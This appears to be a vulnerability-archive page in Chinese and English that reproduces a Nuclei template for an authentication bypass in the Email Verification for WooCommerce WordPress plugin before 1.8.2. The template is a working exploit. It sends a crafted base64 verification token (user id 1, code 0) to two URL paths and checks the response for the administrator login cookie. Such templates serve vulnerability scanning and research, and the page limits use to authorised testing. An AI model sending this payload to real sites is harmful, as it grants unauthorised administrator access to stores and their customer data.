---
title: 'wp-woocommerce-email-verification: Email Verification for WooCommerce < 1.8.2 - Loose Comparison to Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wp-woocommerce-email-verification
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-woocommerce-email-verification.yaml
biupoc_url: https://poc.biu.life/ti/KHroXjdqLPPZ0MkHuS9rK1dxI1Wa5qKkBr_w2rasbBsLxZ1j1sImLwTjqo03HFptegs0yMpz4D5WCDnSieCjP5oZuPxHATf1_w4BXk0zd17fR0bgNFAoVozv1AcWodjLDPXCU_B9Xz7mXt3lUkJhdGK62LfqY44
references:
- https://wpscan.com/vulnerability/0c93832c-83db-4053-8a11-70de966bb3a8/
- https://plugins.trac.wordpress.org/changeset/2312715
- https://www.wordfence.com/threat-intel/vulnerabilities/detail/email-verification-for-woocommerce-181-authentication-bypass
- https://wpscan.com/plugin/email-verification-for-woocommerce/
- https://github.com/wpcodefactory/email-verification-for-woocommerce
---

# wp-woocommerce-email-verification: Email Verification for WooCommerce < 1.8.2 - Loose Comparison to Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KHroXjdqLPPZ0MkHuS9rK1dxI1Wa5qKkBr_w2rasbBsLxZ1j1sImLwTjqo03HFptegs0yMpz4D5WCDnSieCjP5oZuPxHATf1_w4BXk0zd17fR0bgNFAoVozv1AcWodjLDPXCU_B9Xz7mXt3lUkJhdGK62LfqY44) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wp-woocommerce-email-verification
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Email Verification for WooCommerce Wordpress plugin prior to version 1.8.2 contains a loose comparison issue which could allow any user to log in as administrator.

## PoC

```yaml
id: wp-woocommerce-email-verification

info:
  name: Email Verification for WooCommerce < 1.8.2 - Loose Comparison to Authentication Bypass
  author: random_robbie,daffianfo
  severity: critical
  description: |
    Email Verification for WooCommerce Wordpress plugin prior to version 1.8.2  contains a loose comparison issue which could allow any user to log in as administrator.
  reference:
    - https://wpvulndb.com/vulnerabilities/10318
    - https://wpscan.com/vulnerability/0c93832c-83db-4053-8a11-70de966bb3a8
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-288
  metadata:
    max-request: 2
  tags: woocommerce,wp,wpscan,wordpress,wp-plugin,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/my-account/?alg_wc_ev_verify_email=eyJpZCI6MSwiY29kZSI6MH0="
      - "{{BaseURL}}/?alg_wc_ev_verify_email=eyJpZCI6MSwiY29kZSI6MH0="

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - "wordpress_logged_in_[a-z0-9]{32}"

      - type: word
        part: body
        words:
          - "Your account has been activated!"
          - "From your account dashboard you can view your"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100eea72f07a9c4aa6c7ef8ee9b1a5e39b2b8efcf723c1a0d6e4945d4a115575d2b022060bcb62cc94dd0b2a09764025b9a4df29725b953d2ee7f33b3ca96b5cc53bd73:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-woocommerce-email-verification-email-verification-for-woocommerce-1-8-2-loose-compariso.yaml`](../../pocs/2025/2025_wp-woocommerce-email-verification-email-verification-for-woocommerce-1-8-2-loose-compariso.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-woocommerce-email-verification.yaml
- https://wpscan.com/vulnerability/0c93832c-83db-4053-8a11-70de966bb3a8/
- https://plugins.trac.wordpress.org/changeset/2312715
- https://www.wordfence.com/threat-intel/vulnerabilities/detail/email-verification-for-woocommerce-181-authentication-bypass
- https://wpscan.com/plugin/email-verification-for-woocommerce/
- https://github.com/wpcodefactory/email-verification-for-woocommerce
